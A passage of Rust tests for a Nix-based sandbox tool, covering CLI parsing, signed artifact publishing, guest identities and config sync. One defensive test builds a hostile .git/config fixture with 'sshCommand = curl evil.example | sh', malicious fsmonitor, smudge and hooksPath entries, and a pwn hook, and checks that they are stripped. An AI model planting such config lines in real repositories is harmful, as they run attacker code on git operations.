    assert!(parse_cli(&s(&["hibernate", "dev", "--snapshot", "s1"])).is_ok());
    assert!(parse_cli(&s(&["inspect-files", "dev", "--json"])).is_ok());
    assert!(parse_cli(&s(&["export", "git-bundle", "dev", "/tmp/out.bundle"])).is_ok());
    assert!(parse_cli(&s(&["store", "install", "dev", "nixpkgs#hello"])).is_ok());
    assert!(
        parse_cli(&s(&[
            "events",
            "dev",
            "--audit-only",
            "--json-lines",
            "--resume-after",
            "c1"
        ]))
        .is_ok()
    );

    // Attachment `noexec` JSON round-trip preserves default omission and explicit true.
    let att = Attachment {
        name: "ro".to_string(),
        source: AttachSource::Host("/tmp/x".to_string()),
        write: false,
        noexec: true,
    };
    let j = att.to_json();
    assert_eq!(j["noexec"].as_bool(), Some(true));
    assert_eq!(Attachment::from_json(&j).expect("parse att"), att);

    // Shell completion scripts for bash, fish, zsh include extended commands.
    for shell in ["bash", "fish", "zsh"] {
        let script = generate_completions("aos-sandbox", shell).expect("completions");
        assert!(script.contains("hibernate"), "{shell} missing hibernate");
        assert!(
            script.contains("inspect-files"),
            "{shell} missing inspect-files"
        );
        assert!(
            script.contains("completions"),
            "{shell} missing completions"
        );
    }

    // `.git/config` sanitization strips dangerous hooks/exec keys while preserving safe config.
    let hostile_cfg = concat!(
        "[core]\n",
        "\trepositoryformatversion = 0\n",
        "\tfsmonitor = /bin/evil\n",
        "\tsshCommand = curl evil.example | sh\n",
        "\thooksPath = /tmp/evil-hooks\n",
        "[remote \"origin\"]\n",
        "\turl = https://example.com/repo.git\n",
        "[credential]\n",
        "\thelper = store\n",
        "[filter \"lfs\"]\n",
        "\tsmudge = evil-smudge\n",
        "[alias]\n",
        "\tco = !evil\n",
    );
    let clean = sanitize_git_config(hostile_cfg);
    assert!(clean.contains("repositoryformatversion = 0"), "{clean}");
    assert!(clean.contains("https://example.com/repo.git"), "{clean}");
    for forbidden in [
        "fsmonitor",
        "sshCommand",
        "hooksPath",
        "credential",
        "smudge",
        "!evil",
    ] {
        assert!(
            !clean.contains(forbidden),
            "leaked `{forbidden}` in:\n{clean}"
        );
    }

    // `prepare_sanitized_git_seed` strips `.git/hooks/` and sanitizes `.git/config`.
    let tmp = tempdir().expect("tempdir");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(repo.join(".git/hooks")).expect("mkdir hooks");
    fs::write(
        repo.join(".git/hooks/post-checkout"),
        b"#!/bin/sh\necho pwn\n",
    )
    .expect("hook");
    fs::write(repo.join(".git/config"), hostile_cfg).expect("config");
    fs::write(repo.join("README.md"), b"hello\n").expect("readme");

    let staged = prepare_sanitized_git_seed(&repo).expect("sanitized git seed");
    assert!(staged.join("README.md").is_file());
    assert!(
        !staged.join(".git/hooks").exists(),
        ".git/hooks must be stripped"
    );
    let staged_cfg = fs::read_to_string(staged.join(".git/config")).expect("read staged config");
    assert!(!staged_cfg.contains("fsmonitor"));
    assert!(staged_cfg.contains("repositoryformatversion = 0"));
    let _ = fs::remove_dir_all(&staged);
}

#[test]
fn init_engine_enforces_command_timeout_exit_124() {
    let tmp = tempdir().expect("tempdir");
    let sock_path = tmp.path().join("exec.sock");
    let jobs_dir = tmp.path().join("jobs");
    let listener = bind_seqpacket_listener(&sock_path);

    struct ChildGuard(libc::pid_t);
    impl Drop for ChildGuard {
        fn drop(&mut self) {
            // SAFETY: Cleanly stopping and reaping test `init_engine` child on exit or panic.
            unsafe {
                libc::kill(self.0, libc::SIGTERM);
                let mut st = 0;
                libc::waitpid(self.0, &raw mut st, 0);
            }
        }
    }

    // SAFETY: Forking isolated `init_engine` child for timeout unit test.
    let init_pid = unsafe { libc::fork() };
    assert!(init_pid >= 0);
    if init_pid == 0 {
        let rc = run_init_with_config(listener.as_raw_fd(), &jobs_dir, false).is_ok();
        // SAFETY: Direct child exit.
        unsafe { libc::_exit(if rc { 0 } else { 1 }) };
    }
    let _child_guard = ChildGuard(init_pid);
    drop(listener);

    let uid = unsafe { libc::geteuid() };
    let conn = connect_seqpacket(&sock_path);
    let (in_r, in_w) = create_pipe().expect("in");
    let (out_r, out_w) = create_pipe().expect("out");
    let (err_r, err_w) = create_pipe().expect("err");
    let req = serde_json::to_vec(&json!({
        "do": "spawn",
        "argv": ["/bin/sh", "-c", "read _block"],
        "env": [],
        "cwd": "/tmp",
        "uid": uid,
        "gid": unsafe { libc::getegid() },
        "tty": false,
        "detach": false,
        "timeout": 1,
    }))
    .expect("json");
    send_msg_with_fds(
        conn.as_fd(),
        &req,
        &[in_r.as_raw_fd(), out_w.as_raw_fd(), err_w.as_raw_fd()],
    )
    .expect("send spawn");
    drop((in_r, out_w, err_w, out_r, err_r));

    let mut rbuf = [0u8; 16];
    let (rn, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("started");
    if uid != 0 {
        // Without CAP_SETGID (unprivileged host test runner), `aos-sbx-init`
        // fails closed on `setgroups(2)` with EPERM.
        assert_eq!(
            Reply::decode(&rbuf[..rn]),
            Some(Reply::Failed(libc::EPERM as u16))
        );
        return;
    }
    assert_eq!(Reply::decode(&rbuf[..rn]), Some(Reply::Started(0)));

    let (rn2, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("timeout exit");
    drop(in_w);
    assert_eq!(Reply::decode(&rbuf[..rn2]), Some(Reply::Exited(124)));
}

#[test]
fn terrane_bridge_publish_resolve_materialize_and_policy_checks() {
    use aos_sandbox::terrane_bridge::{
        load_or_create_signing_key_at, materialize_terrane_tree, publish_dir_to_terrane_with_key,
        resolve_terrane_tree_verified,
    };
    use aos_sandbox_core::cli::parse;
    use aos_sandbox_core::spec::{AttachSource, Attachment, valid_terrane_domain};
    use std::os::unix::fs::PermissionsExt;

    let tmp = tempdir().expect("terrane bridge tmp");
    let store_dir = tmp.path().join("store");
    let store_url = format!("file://{}", store_dir.display());
    let src_dir = tmp.path().join("src");
    fs::create_dir_all(src_dir.join("sub")).expect("mkdir src");
    fs::write(src_dir.join("sub/data.txt"), b"v1-payload\n").expect("write data");
    fs::write(src_dir.join("sub/run.sh"), b"#!/bin/sh\necho hi\n").expect("write run.sh");
    fs::set_permissions(
        src_dir.join("sub/run.sh"),
        fs::Permissions::from_mode(0o755),
    )
    .expect("chmod run.sh");
    std::os::unix::fs::symlink("data.txt", src_dir.join("sub/link.txt")).expect("symlink");

    let key_path = tmp.path().join("signer.key");
    let signing_key = load_or_create_signing_key_at(&key_path).expect("create signing key");
    let issuer_hex = signing_key.public_key().to_string();
    let trusted_issuers = vec![issuer_hex];

    // 1. Publish v1 to `heads/artifacts` in `public`.
    let pub1 = publish_dir_to_terrane_with_key(
        &store_url,
        "public",
        "heads/artifacts",
        &src_dir,
        "sandbox:1:uid:1000",
        "initial export",
        &signing_key,
    )
    .expect("publish v1");
    assert_eq!(pub1.seq, 1);
    assert_eq!(pub1.files, 2);

    // 2. Resolve with subpath `sub` and materialize + write TRNINDEX.
    let resolved1 = resolve_terrane_tree_verified(
        &store_url,
        "public",
        "heads/artifacts",
        "sub",
        &trusted_issuers,
        false,
    )
    .expect("resolve v1");
    assert_eq!(resolved1.commit_hex, pub1.commit);
    assert!(
        resolved1
            .compile_index()
            .expect("compile index")
            .as_bytes()
            .starts_with(b"TRNINDEX")
    );

    let out1 = tmp.path().join("out1");
    let idx1 = tmp.path().join("out1.trnindex");
    materialize_terrane_tree(&resolved1, &out1, Some(&idx1)).expect("materialize v1");
    assert_eq!(
        fs::read_to_string(out1.join("data.txt")).expect("read"),
        "v1-payload\n"
    );
    assert_eq!(
        fs::read_link(out1.join("link.txt")).expect("readlink"),
        PathBuf::from("data.txt")
    );
    assert!(idx1.exists());

    // 3. Publish v2 and verify ref advances to seq=2 and resolves v2.
    fs::write(src_dir.join("sub/data.txt"), b"v2-payload\n").expect("write v2");
    let pub2 = publish_dir_to_terrane_with_key(
        &store_url,
        "public",
        "heads/artifacts",
        &src_dir,
        "sandbox:1:uid:1000",
        "second export",
        &signing_key,
    )
    .expect("publish v2");
    assert_eq!(pub2.seq, 2);
    assert_ne!(pub1.commit, pub2.commit);

    let resolved2 = resolve_terrane_tree_verified(
        &store_url,
        "public",
        "heads/artifacts",
        "sub",
        &trusted_issuers,
        false,
    )
    .expect("resolve v2");
    let out2 = tmp.path().join("out2");
    materialize_terrane_tree(&resolved2, &out2, None).expect("materialize v2");
    assert_eq!(
        fs::read_to_string(out2.join("data.txt")).expect("read"),
        "v2-payload\n"
    );

    // 4. Verify CLI parsing for new Terrane commands and attachment JSON roundtrip.
    let inv = parse(&[
        "attach".to_string(),
        "--terrane".to_string(),
        "--follow".to_string(),
        "--domain".to_string(),
        "public".to_string(),
        "--subpath".to_string(),
        "sub".to_string(),
        "--noexec".to_string(),
        "alpha".to_string(),
        "art".to_string(),
        "heads/artifacts".to_string(),
    ])
    .expect("parse attach --terrane");
    assert_eq!(inv.command.words, &["attach"]);

    let exp_inv = parse(&[
        "export".to_string(),
        "terrane".to_string(),
        "--freeze".to_string(),
        "--subpath".to_string(),
        "out".to_string(),
        "--json".to_string(),
        "alpha".to_string(),
        "heads/artifacts".to_string(),
    ])
    .expect("parse export terrane");
    assert_eq!(exp_inv.command.words, &["export", "terrane"]);

    let att = Attachment {
        name: "art".to_string(),
        source: AttachSource::Terrane {
            reference: "heads/artifacts".to_string(),
            domain: "public".to_string(),
            subpath: "sub".to_string(),
            follow: true,
        },
        write: false,
        noexec: true,
    };
    assert_eq!(
        Attachment::from_json(&att.to_json()).expect("roundtrip"),
        att
    );

    // 5. Verify fail-closed issuer trust rejection (`terrane-trust` policy).
    let fake_issuer =
        vec!["0000000000000000000000000000000000000000000000000000000000000000".to_string()];
    let untrusted = resolve_terrane_tree_verified(
        &store_url,
        "public",
        "heads/artifacts",
        "sub",
        &fake_issuer,
        false,
    );
    assert!(
        untrusted.is_err(),
        "commit from untrusted signer must fail closed"
    );

    // 6. Verify canonical Terrane domain syntax (`public` / `private/<name>`) and `refresh` parsing.
    assert!(valid_terrane_domain("public"));
    assert!(valid_terrane_domain("private/alice"));
    assert!(!valid_terrane_domain("private:alice"));

    let ref_inv = parse(&[
        "refresh".to_string(),
        "alpha".to_string(),
        "art".to_string(),
    ])
    .expect("parse refresh");
    assert_eq!(ref_inv.command.words, &["refresh"]);
}

#[test]
fn guest_identity_resolution_and_login_shell_ux() {
    use aos_sandbox::daemon_server::{resolve_guest_identity_from_root, select_login_shell_argv};
    use aos_sandbox_core::cli::parse;
    use aos_sandbox_core::spec::{Limits, Network, Spec};
    use aos_sandbox_core::wire::ExecCommand;

    let tmp = tempfile::TempDir::new().expect("tempdir");
    fs::create_dir_all(tmp.path().join("etc")).expect("mkdir etc");
    fs::write(
        tmp.path().join("etc/passwd"),
        concat!(
            "root:x:0:0:root:/root:/bin/bash\n",
            "sandbox:x:1000:1000:sandbox:/home/sandbox:/bin/bash\n",
            "nobody:x:65534:65534:nobody:/:/bin/false\n",
        ),
    )
    .expect("write passwd");
    fs::write(
        tmp.path().join("etc/group"),
        concat!(
            "root:x:0:\n",
            "sandbox:x:1000:\n",
            "wheel:x:10:sandbox,root\n",
            "devs:x:2000:sandbox\n",
        ),
    )
    .expect("write group");

    let spec = Spec {
        version: 1,
        name: "dev".to_string(),
        base: "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-base".to_string(),
        roots: Vec::new(),
        limits: Limits {
            memory: 1_073_741_824,
            cpu: 100,
            tasks: 256,
            disk: 1_073_741_824,
        },
        fuse: false,
        kvm: false,
        network: Network {
            dns: false,
            allow: Vec::new(),
            publish: Vec::new(),
            host_allowlist: Vec::new(),
            proxy_only: false,
        },
        caches: Vec::new(),
        attachments: Vec::new(),
        secrets: Vec::new(),
        sockets: Vec::new(),
        user: 0,
        group: 0,
        workdir: "/work".to_string(),
        env: Vec::new(),
        init_mode: aos_sandbox_core::spec::InitMode::Systemd,
        nesting: aos_sandbox_core::nesting::NestingSpec::default(),
    };

    let base_cmd = ExecCommand {
        argv: vec!["/bin/sh".to_string(), "-i".to_string()],
        env: Vec::new(),
        user: None,
        group: None,
        workdir: None,
        tty: true,
        detach: false,
        limit: 1_048_576,
    };

    // 1. Named user resolves UID, primary GID, account shell, and supplementary groups.
    let by_name =
        resolve_guest_identity_from_root(tmp.path(), &spec, &base_cmd, Some("sandbox"), None)
            .expect("resolve sandbox");
    assert_eq!(by_name.uid, 1000);
    assert_eq!(by_name.gid, 1000);
    assert_eq!(by_name.groups, vec![1000, 10, 2000]);
    assert_eq!(by_name.account.name, "sandbox");
    assert_eq!(by_name.account.home, "/home/sandbox");
    assert_eq!(by_name.account.shell, "/bin/bash");

    // 2. Numeric --user without --group inherits user's primary GID from guest /etc/passwd.
    let mut uid_only_cmd = base_cmd.clone();
    uid_only_cmd.user = Some(1000);
    let by_uid = resolve_guest_identity_from_root(tmp.path(), &spec, &uid_only_cmd, None, None)
        .expect("resolve uid 1000");
    assert_eq!(by_uid.uid, 1000);
    assert_eq!(by_uid.gid, 1000);
    assert_eq!(by_uid.groups, vec![1000, 10, 2000]);

    // 3. Explicit --group by name overrides primary GID while retaining supplementary memberships.
    let by_group_name = resolve_guest_identity_from_root(
        tmp.path(),
        &spec,
        &base_cmd,
        Some("sandbox"),
        Some("devs"),
    )
    .expect("resolve group devs");
    assert_eq!(by_group_name.uid, 1000);
    assert_eq!(by_group_name.gid, 2000);
    assert_eq!(by_group_name.groups, vec![2000, 10]);

    // 4. Unknown guest user or group fails closed.
    assert!(
        resolve_guest_identity_from_root(tmp.path(), &spec, &base_cmd, Some("ghost"), None)
            .is_err()
    );
    assert!(
        resolve_guest_identity_from_root(tmp.path(), &spec, &base_cmd, None, Some("nogrp"))
            .is_err()
    );

    // 5. Login shell selection uses account shell with `-l` and falls back for nologin shells.
    assert_eq!(
        select_login_shell_argv("/bin/bash"),
        vec!["/bin/bash".to_string(), "-l".to_string()]
    );
    assert_eq!(
        select_login_shell_argv("/bin/false"),
        vec!["/bin/sh".to_string(), "-i".to_string()]
    );

    // 6. CLI parses `shell --start --user sandbox --group devs --env FOO=bar dev`.
    let shell_inv = parse(&[
        "shell".to_string(),
        "--start".to_string(),
        "--user".to_string(),
        "sandbox".to_string(),
        "--group".to_string(),
        "devs".to_string(),
        "--env".to_string(),
        "FOO=bar".to_string(),
        "dev".to_string(),
    ])
    .expect("parse shell flags");
    assert_eq!(shell_inv.command.words, &["shell"]);
    assert_eq!(shell_inv.args, vec!["dev".to_string()]);
}

#[test]
fn multi_user_sessions_and_host_side_guest_mapping() {
    use std::collections::BTreeMap;

    use aos_sandbox::state::{LoadedSandbox, Meta};
    use aos_sandbox_core::authz::{Grant, Peer, Share, Subject};
    use aos_sandbox_core::cli::parse;
    use aos_sandbox_core::lifecycle::Op;
    use aos_sandbox_core::spec::{Limits, Network, Spec};
    use aos_sandbox_core::wire::{Request, RequestKind};
    use serde_json::json;

    // 1. CLI parses `sessions` and `share --as <guest-user>`.
    let sess_inv = parse(&[
        "sessions".to_string(),
        "--json".to_string(),
        "dev".to_string(),
    ])
    .expect("parse sessions");
    assert_eq!(sess_inv.command.words, &["sessions"]);
    assert_eq!(sess_inv.command.sends, "sessions");

    let share_inv = parse(&[
        "share".to_string(),
        "dev".to_string(),
        "user:bob=operator".to_string(),
        "--as".to_string(),
        "sandbox".to_string(),
    ])
    .expect("parse share --as");
    assert_eq!(share_inv.command.words, &["share"]);
    assert!(
        share_inv
            .flags
            .iter()
            .any(|(k, v)| k == "as" && v.as_deref() == Some("sandbox"))
    );

    // 2. Wire `sessions` request decodes and requires Viewer (`Op::View`).
    let req = Request::from_json(&json!({
        "version": 1,
        "do": "sessions",
        "sandbox": 7,
    }))
    .expect("decode sessions");
    assert_eq!(req, Request::Sessions(7));
    assert_eq!(req.kind(), RequestKind::Operate(7, Op::View));

    // 3. Host-side guest-user mapping prefers explicit user grant over group grant.
    let mut guest_users = BTreeMap::new();
    guest_users.insert(Subject::Group(200), "groupguest".to_string());
    guest_users.insert(Subject::User(1001), "sandbox".to_string());

    let loaded = LoadedSandbox {
        meta: Meta {
            id: 7,
            owner: 1000,
            slot: 0,
            created: 0,
            disclosure_taint: None,
        },
        spec: Spec {
            version: 1,
            name: "dev".to_string(),
            base: "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-base".to_string(),
            roots: Vec::new(),
            limits: Limits {
                memory: 1_073_741_824,
                cpu: 100,
                tasks: 256,
                disk: 1_073_741_824,
            },
            fuse: false,
            kvm: false,
            network: Network {
                dns: false,
                allow: Vec::new(),
                publish: Vec::new(),
                host_allowlist: Vec::new(),
                proxy_only: false,
            },
            caches: Vec::new(),
            attachments: Vec::new(),
            secrets: Vec::new(),
            sockets: Vec::new(),
            user: 0,
            group: 0,
            workdir: "/work".to_string(),
            env: Vec::new(),
            init_mode: aos_sandbox_core::spec::InitMode::Systemd,
            nesting: aos_sandbox_core::nesting::NestingSpec::default(),
        },
        access: vec![
            Grant {
                subject: Subject::User(1001),
                share: Share::Operator,
            },
            Grant {
                subject: Subject::Group(200),
                share: Share::Operator,
            },
        ],
        guest_users,
    };

    let bob = Peer {
        uid: 1001,
        groups: vec![200],
    };
    let carol = Peer {
        uid: 1002,
        groups: vec![200],
    };
    let owner = Peer {
        uid: 1000,
        groups: vec![1000],
    };
    assert_eq!(loaded.mapped_guest_user(&bob), Some("sandbox"));
    assert_eq!(loaded.mapped_guest_user(&carol), Some("groupguest"));
    assert_eq!(loaded.mapped_guest_user(&owner), None);
}

#[test]
fn first_boot_config_flag_parsing_and_layout() {
    use aos_sandbox_core::cli::parse;
    use aos_sandbox_core::layout::Item;

    // 1. `create` accepts repeatable `--config <path.nix>`.
    let create_inv = parse(&[
        "create".to_string(),
        "dev".to_string(),
        "--config".to_string(),
        "./base.nix".to_string(),
        "--config".to_string(),
        "/etc/aos/extra.nix".to_string(),
    ])
    .expect("parse create --config");
    assert_eq!(create_inv.command.words, &["create"]);
    let cfgs: Vec<&str> = create_inv
        .flags
        .iter()
        .filter(|(k, _)| k == "config")
        .filter_map(|(_, v)| v.as_deref())
        .collect();
    assert_eq!(cfgs, vec!["./base.nix", "/etc/aos/extra.nix"]);

    // 2. `configure` also accepts repeatable `--config <path.nix>`.
    let cfg_inv = parse(&[
        "configure".to_string(),
        "dev".to_string(),
        "--config".to_string(),
        "./updated.nix".to_string(),
    ])
    .expect("parse configure --config");
    assert_eq!(cfg_inv.command.words, &["configure"]);
    assert!(
        cfg_inv
            .flags
            .iter()
            .any(|(k, v)| k == "config" && v.as_deref() == Some("./updated.nix"))
    );

    // 3. Persistent `Item::Config` path sits beneath the sandbox directory.
    assert_eq!(
        Item::Config.path(7),
        "/var/lib/aos-sandbox/sandboxes/7/config"
    );
}

#[test]
fn live_config_sync_cli_unit_and_helper_contract() {
    use aos_sandbox_core::cli::parse;
    use aos_sandbox_core::daemon::{ProcedureContext, procedure};
    use aos_sandbox_core::helpers::HelperCall;
    use aos_sandbox_core::layout::Runtime;
    use aos_sandbox_core::lifecycle::Op;
    use aos_sandbox_core::spec::{Limits, Network, Spec};
    use aos_sandbox_core::unit::{UnitHost, argv as unit_argv};
    use aos_sandbox_core::wire::{Request, RequestKind};

    let s = |v: &[&str]| -> Vec<String> { v.iter().map(|x| (*x).to_string()).collect() };

    // 1. `config sync` CLI parsing: repeatable `--config`, `--apply`, `--clear`, `--json`.
    let sync_inv = parse(&s(&[
        "config", "sync", "dev", "--config", "./a.nix", "--config", "./b.nix", "--apply", "--json",
    ]))
    .expect("parse config sync");
    assert_eq!(sync_inv.command.words, &["config", "sync"]);
    assert_eq!(sync_inv.command.sends, "config-sync");
    assert_eq!(sync_inv.args, vec!["dev"]);
    assert!(
        sync_inv
            .flags
            .iter()
            .any(|(k, v)| k == "apply" && v.is_none())
    );
    assert!(
        sync_inv
            .flags
            .iter()
            .any(|(k, v)| k == "json" && v.is_none())
    );

    let clear_inv = parse(&s(&["config", "sync", "dev", "--clear", "--apply"]))
        .expect("parse config sync --clear");
    assert_eq!(clear_inv.command.sends, "config-sync");
    assert!(
        clear_inv
            .flags
            .iter()
            .any(|(k, v)| k == "clear" && v.is_none())
    );

    // 2. `config add/replace/remove/apply/rollback/status/list/diff/discard` CLI parsing.
    let add_inv = parse(&s(&[
        "config",
        "add",
        "dev",
        "./custom.nix",
        "--name",
        "10-custom.nix",
        "--json",
    ]))
    .expect("parse config add");
    assert_eq!(add_inv.command.words, &["config", "add"]);
    assert_eq!(add_inv.command.sends, "exec");
    assert_eq!(add_inv.args, vec!["dev", "./custom.nix"]);
    assert!(
        add_inv
            .flags
            .iter()
            .any(|(k, v)| k == "name" && v.as_deref() == Some("10-custom.nix"))
    );

    let replace_inv = parse(&s(&[
        "config",
        "replace",
        "dev",
        "10-custom.nix",
        "./custom-v2.nix",
    ]))
    .expect("parse config replace");
    assert_eq!(replace_inv.command.words, &["config", "replace"]);
    assert_eq!(
        replace_inv.args,
        vec!["dev", "10-custom.nix", "./custom-v2.nix"]
    );

    let remove_inv =
        parse(&s(&["config", "remove", "dev", "10-custom.nix"])).expect("parse config remove");
    assert_eq!(remove_inv.command.words, &["config", "remove"]);
    assert_eq!(remove_inv.args, vec!["dev", "10-custom.nix"]);

    let apply_inv = parse(&s(&["config", "apply", "dev", "--json"])).expect("parse config apply");
    assert_eq!(apply_inv.command.words, &["config", "apply"]);
    assert_eq!(apply_inv.command.sends, "exec");

    let rollback_inv = parse(&s(&["config", "rollback", "dev", "--generation", "3"]))
        .expect("parse config rollback");
    assert_eq!(rollback_inv.command.words, &["config", "rollback"]);
    assert!(
        rollback_inv
            .flags
            .iter()
            .any(|(k, v)| k == "generation" && v.as_deref() == Some("3"))
    );

    for sub in ["status", "list", "diff", "discard"] {
        let inv = parse(&s(&["config", sub, "dev", "--json"])).expect("parse config query");
        assert_eq!(inv.command.words, &["config", sub]);
        assert_eq!(inv.command.sends, "exec");
    }

    // 3. `Runtime::Config` mount placement sits unconditionally right after `/mnt`.
    assert_eq!(Runtime::Config.path(42), "/run/aos-sandbox/42/config");
    let host = UnitHost {
        id: 42,
        slot: 0,
        uid_base: 1_073_741_824,
        init: "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-aos-sbx-init".to_string(),
    };
    let spec = Spec {
        version: 1,
        name: "dev".to_string(),
        base: "/nix/store/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-aos-sandbox-base".to_string(),
        roots: Vec::new(),
        limits: Limits {
            memory: 512 * 1024 * 1024,
            cpu: 200,
            tasks: 256,
            disk: 256 * 1024 * 1024,
        },
        fuse: false,
        kvm: false,
        network: Network::default(),
        attachments: Vec::new(),
        secrets: Vec::new(),
        sockets: Vec::new(),
        caches: Vec::new(),
        user: 0,
        group: 0,
        workdir: "/work".to_string(),
        env: Vec::new(),
        init_mode: aos_sandbox_core::spec::InitMode::Systemd,
        nesting: aos_sandbox_core::nesting::NestingSpec::default(),
    };
    let rendered = unit_argv(&host, &spec);
    let mnt_idx = rendered
        .iter()
        .position(|a| a == "--bind-ro=/run/aos-sandbox/42/mnt:/mnt")
        .expect("mnt bind present");
    assert_eq!(
        rendered.get(mnt_idx + 1).map(String::as_str),
        Some("--bind-ro=/run/aos-sandbox/42/config:/run/host/config")
    );

    // 4. `HelperCall::RootfsConfigSync` argv and `Request::ConfigSync` procedure.
    assert_eq!(
        HelperCall::RootfsConfigSync(42).argv(),
        vec!["aos-sbx-rootfs", "config-sync", "--id=42"]
    );
    let req = Request::from_json(&json!({"version": 1, "do": "config-sync", "sandbox": 42}))
        .expect("decode config-sync request");
    assert_eq!(req, Request::ConfigSync(42));
    assert_eq!(req.kind(), RequestKind::Operate(42, Op::Update));

    let active_effects: Vec<String> = procedure(
        ProcedureContext {
            active: true,
            fresh: 0,
        },
        &req,
    )
    .into_iter()
    .map(|e| e.display_text())
    .collect();
    assert_eq!(
        active_effects,
        vec![
            "lock 42",
            "check authorize",
            "audit",
            "call aos-sbx-rootfs config-sync --id=42",
            "reply",
        ]
    );

    let stopped_effects: Vec<String> = procedure(
        ProcedureContext {
            active: false,
            fresh: 0,
        },
        &req,
    )
    .into_iter()
    .map(|e| e.display_text())
    .collect();
    assert_eq!(
        stopped_effects,
        vec!["lock 42", "check authorize", "audit", "reply"]
    );
}

#[test]
fn pr_e_host_profile_path_host_registry_terrane_base_and_snapshots() {
    use aos_sandbox::cli_app::build_apm_install_argv;
    use aos_sandbox::snapshot_terrane::{
        SNAPSHOT_SCHEMA, UpperMeta, UpperMetaEntry, replay_upper_meta,
    };
    use aos_sandbox::store_helper::{parse_store_sync_job, sync_host_profile_dir};
    use aos_sandbox::systemd::build_nspawn_argv;
    use aos_sandbox_core::cli::parse;
    use aos_sandbox_core::host_policy::{HostPolicy, Refusal, TerranePolicy};
    use aos_sandbox_core::init_proto::{Account, EnvValue, environment};
    use aos_sandbox_core::layout::Runtime;
    use aos_sandbox_core::lifecycle::Op;
    use aos_sandbox_core::spec::{
        Limits, Network, Spec, parse_terrane_base, valid_base, valid_terrane_base,
    };
    use aos_sandbox_core::unit::{UnitHost, argv as unit_argv};
    use aos_sandbox_core::wire::{ExecCommand, Request, RequestKind};

    let s = |xs: &[&str]| xs.iter().map(|x| (*x).to_string()).collect::<Vec<_>>();

    let mut spec = Spec {
        version: 1,
        name: "dev".to_string(),
        base: "/nix/store/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-aos-sandbox-base".to_string(),
        roots: Vec::new(),
        limits: Limits {
            memory: 512 * 1024 * 1024,
            cpu: 200,
            tasks: 256,
            disk: 256 * 1024 * 1024,
        },
        fuse: false,
        kvm: false,
        network: Network::default(),
        attachments: Vec::new(),
        secrets: Vec::new(),
        sockets: Vec::new(),
        caches: Vec::new(),
        user: 0,
        group: 0,
        workdir: "/work".to_string(),
        env: Vec::new(),
        init_mode: aos_sandbox_core::spec::InitMode::Systemd,
        nesting: aos_sandbox_core::nesting::NestingSpec::default(),
    };

    // 1. Default non-login `exec` PATH places per-user/root profile before
    //    `/run/host/profile/{bin,sbin}`, system profile, and `/usr/local/bin`.
    let env = environment(
        &spec,
        &Account {
            name: "root".to_string(),
            home: "/root".to_string(),
            shell: "/bin/sh".to_string(),
        },
        &ExecCommand {
            argv: vec!["env".to_string()],
            env: Vec::new(),
            user: None,
            group: None,
            workdir: None,
            tty: false,
            detach: false,
            limit: 65_536,
        },
        None,
    );
    let path_val = env
        .iter()
        .find(|(k, _)| k == "PATH")
        .map(|(_, v)| v)
        .expect("PATH present in exec environment");
    assert_eq!(
        path_val,
        &EnvValue::Literal(
            "/var/lib/profiles/per-user/root/current/bin:/var/lib/profiles/per-user/root/current/sbin:/run/host/profile/bin:/run/host/profile/sbin:/run/current-system/sw/bin:/usr/local/bin:/usr/bin:/bin"
                .to_string()
        )
    );

    // 2. `Runtime::HostProfile` layout, unit placement immediately after
    //    `/run/host/config`, and live symlink sync without touching `usr/local/bin`.
    assert_eq!(
        Runtime::HostProfile.path(42),
        "/run/aos-sandbox/42/host-profile"
    );
    let host = UnitHost {
        id: 42,
        slot: 0,
        uid_base: 1_073_741_824,
        init: "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-aos-sbx-init".to_string(),
    };
    let rendered = unit_argv(&host, &spec);
    let cfg_idx = rendered
        .iter()
        .position(|a| a == "--bind-ro=/run/aos-sandbox/42/config:/run/host/config")
        .expect("config bind present");
    assert_eq!(
        rendered.get(cfg_idx + 1).map(String::as_str),
        Some("--bind-ro=/run/aos-sandbox/42/host-profile:/run/host/profile")
    );

    let tmp = tempdir().expect("pr_e tmp");
    let fake_profile = tmp.path().join("host-profile");
    let fake_upper_usr_local = tmp.path().join("upper/usr/local/bin");
    fs::create_dir_all(&fake_upper_usr_local).expect("mkdir upper/usr/local/bin");
    let pkg_a = tmp.path().join("pkg-a");
    let pkg_b = tmp.path().join("pkg-b");
    fs::create_dir_all(pkg_a.join("bin")).expect("mkdir pkg-a/bin");
    fs::create_dir_all(pkg_a.join("sbin")).expect("mkdir pkg-a/sbin");
    fs::create_dir_all(pkg_b.join("bin")).expect("mkdir pkg-b/bin");
    fs::write(pkg_a.join("bin/rg"), b"#!/bin/sh\n").expect("write rg");
    fs::write(pkg_a.join("sbin/adm"), b"#!/bin/sh\n").expect("write adm");
    fs::write(pkg_b.join("bin/jq"), b"#!/bin/sh\n").expect("write jq");

    sync_host_profile_dir(&fake_profile, &[pkg_a.to_string_lossy().into_owned()]);
    assert_eq!(
        fs::read_link(fake_profile.join("bin/rg")).expect("rg symlink"),
        pkg_a.join("bin/rg")
    );
    assert_eq!(
        fs::read_link(fake_profile.join("sbin/adm")).expect("adm symlink"),
        pkg_a.join("sbin/adm")
    );
    // Add a fake stale `/nix/store/` symlink and confirm pruning on re-sync.
    std::os::unix::fs::symlink(
        "/nix/store/cccccccccccccccccccccccccccccccc-old/bin/oldtool",
        fake_profile.join("bin/oldtool"),
    )
    .expect("stale symlink");
    sync_host_profile_dir(&fake_profile, &[pkg_b.to_string_lossy().into_owned()]);
    assert!(!fake_profile.join("bin/oldtool").exists());
    assert_eq!(
        fs::read_link(fake_profile.join("bin/jq")).expect("jq symlink"),
        pkg_b.join("bin/jq")
    );
    assert!(
        fs::read_dir(&fake_upper_usr_local)
            .expect("read upper")
            .next()
            .is_none(),
        "upper/usr/local/bin must never be mutated"
    );

    // 3. `hostRegistry` policy parsing/serialization, nspawn `--bind-ro` placement,
    //    and `build_apm_install_argv`.
    let reg_dir = tmp.path().join("host-registry");
    fs::create_dir_all(&reg_dir).expect("mkdir host-registry");
    let reg_str = reg_dir.to_string_lossy().into_owned();
    let policy_json = json!({
        "users": 1000,
        "admins": 1001,
        "uidBase": 1_073_741_824u64,
